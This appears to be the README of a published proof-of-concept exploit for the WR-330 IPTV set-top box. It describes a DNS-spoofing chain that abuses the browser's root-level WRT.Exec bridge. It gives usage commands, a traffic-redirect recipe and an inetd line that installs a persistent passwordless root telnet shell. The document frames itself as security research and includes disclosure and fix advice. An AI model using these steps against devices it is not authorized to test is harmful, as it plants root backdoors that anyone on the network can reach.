# WR-330 persistent root telnet — PoC

> **Authorized testing only.** This code is published for security research
> and for owners of the affected device. Do not run it against equipment you
> do not own or have permission to test.

## Target

- WRTech **WR-330** IPTV set-top / router, Ufanet-branded (Amlogic S805)
- Firmware: Linux 3.10.33, Qt5/WebKit `minibrowser`,
  `libwrt stbapp ver: 2 rev: 220`
- Portal: `http://web.iptv.ufanet.ru/` (plain HTTP)

## Vulnerability

The built-in `minibrowser` injects a privileged JavaScript object named
`WRT` into every page it renders. `WRT.Exec(cmd)` executes `cmd` through
`/bin/sh -c` **as root**. Because the portal is fetched over plain HTTP,
whoever controls DNS for the portal hostname can serve a page that runs
arbitrary commands as root.

`portal.html` uses that primitive to install a stock busybox `telnetd`
service:

```
telnet stream tcp nowait root /usr/sbin/telnetd telnetd -l /bin/sh
```

It then restarts the system's own `inetd` via `/etc/init.d/S41inetd`.
`/etc/inetd.conf` lives on the writable UBIFS rootfs, so port 23 is a
passwordless root shell that survives reboots. No other file is changed.

## Requirements

- LAN access to the WR-330.
- The ability to set the device's DNS server (Settings → Network), or any
  other way to make `web.iptv.ufanet.ru` resolve to your host.
- A Linux host with Python 3.7+ and root privileges (to bind ports 53/80).

## Usage

1. Start the PoC:

   ```sh
   sudo python3 exploit.py
   ```

   It auto-detects your LAN IP and default gateway. Override with
   `--listen-ip <ip>` / `--upstream <resolver>` if needed.

2. On the WR-330 set **DNS** to the attacker IP printed by the script,
   then reboot it or restart the portal.

3. The device fetches the portal from the PoC, the page runs
   `WRT.Exec()`, and port 23 opens:

   ```sh
   telnet <router-ip>
   # id
   uid=0(root) gid=0(root) groups=0(root)
   ```

4. Restore the device's DNS to its original value. The root shell is
   local and no longer depends on DNS or on the PoC host.

### If port 80 is already in use

Start the server on another port:

```sh
sudo python3 exploit.py --http-port 8080
```

and redirect the device's HTTP traffic to it (replace `<router-ip>`):

```sh
sudo nft add table ip wr330
sudo nft add chain ip wr330 pre '{ type nat hook prerouting priority -100; }'
sudo nft add rule ip wr330 pre ip saddr <router-ip> tcp dport 80 redirect to :8080
```

`cleanup.sh` removes this table.

## Files

| File | Purpose |
| --- | --- |
| `exploit.py` | DNS spoofer, HTTP server, result beacon |
| `portal.html` | Payload page served to the device |
| `docs/technical.md` | Reverse-engineering notes and exploit chain |
| `cleanup.sh` | Removes host-side nft rules and stops the PoC |

## Uninstall on the device

From the root shell:

```sh
sed -i '/^telnet[[:space:]]/d' /etc/inetd.conf
/etc/init.d/S41inetd restart
```

## Limitations

- Delivery requires control of the device's DNS resolution. This PoC does
  not implement ARP/DHCP interception.
- The installed shell has no authentication. Anyone who can reach port 23
  on the LAN gets root.
- A firmware update or a factory reset may remove the `inetd` entry.
- Tested on the Ufanet WR-330 build described above. Other WRTech models
  and firmware revisions may differ.

## Disclosure

The vendor fix should be twofold: stop exposing a command-capable bridge
(`WRT.Exec`) to untrusted web content, and serve the portal over HTTPS
with certificate validation.

## License

MIT — see [LICENSE](LICENSE).
